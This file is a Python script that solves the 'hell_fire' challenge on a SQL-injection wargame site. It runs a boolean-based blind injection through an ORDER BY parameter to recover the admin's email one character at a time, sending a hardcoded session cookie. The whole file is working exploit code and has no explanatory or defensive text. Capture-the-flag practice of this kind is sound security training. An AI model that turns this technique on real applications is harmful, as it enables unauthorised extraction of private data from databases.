import requests
from urllib.parse import quote
import string

url = "https://los.rubiya.kr/chall/hell_fire_309d5f471fbdd4722d221835380bb805.php"

def req(order):
    res = requests.get(f'{url}?order={quote(order)}', cookies={'PHPSESSID': '6tpqi89iuquoqb8ec50292dv69'})
    return res.text

def leak(payload):
    resp = req(f"(id='admin' and {payload}) DESC")
    return resp.index("admin") < resp.index('rubiya')

length = 0

while True:
    print("Trying:", length)

    if leak(f'length(hex(email))={length}'):
        print("Length:", length)
        break

    length += 1

charset = string.digits + string.ascii_lowercase
email = ''

while len(email) < length:
    for char in charset:
        print("Trying:", char, '|', email)

        if leak(f"hex(email) like '{email}{char}%'"):
            email += char
            break

email = bytes.fromhex(email).decode()

print("Email:", email)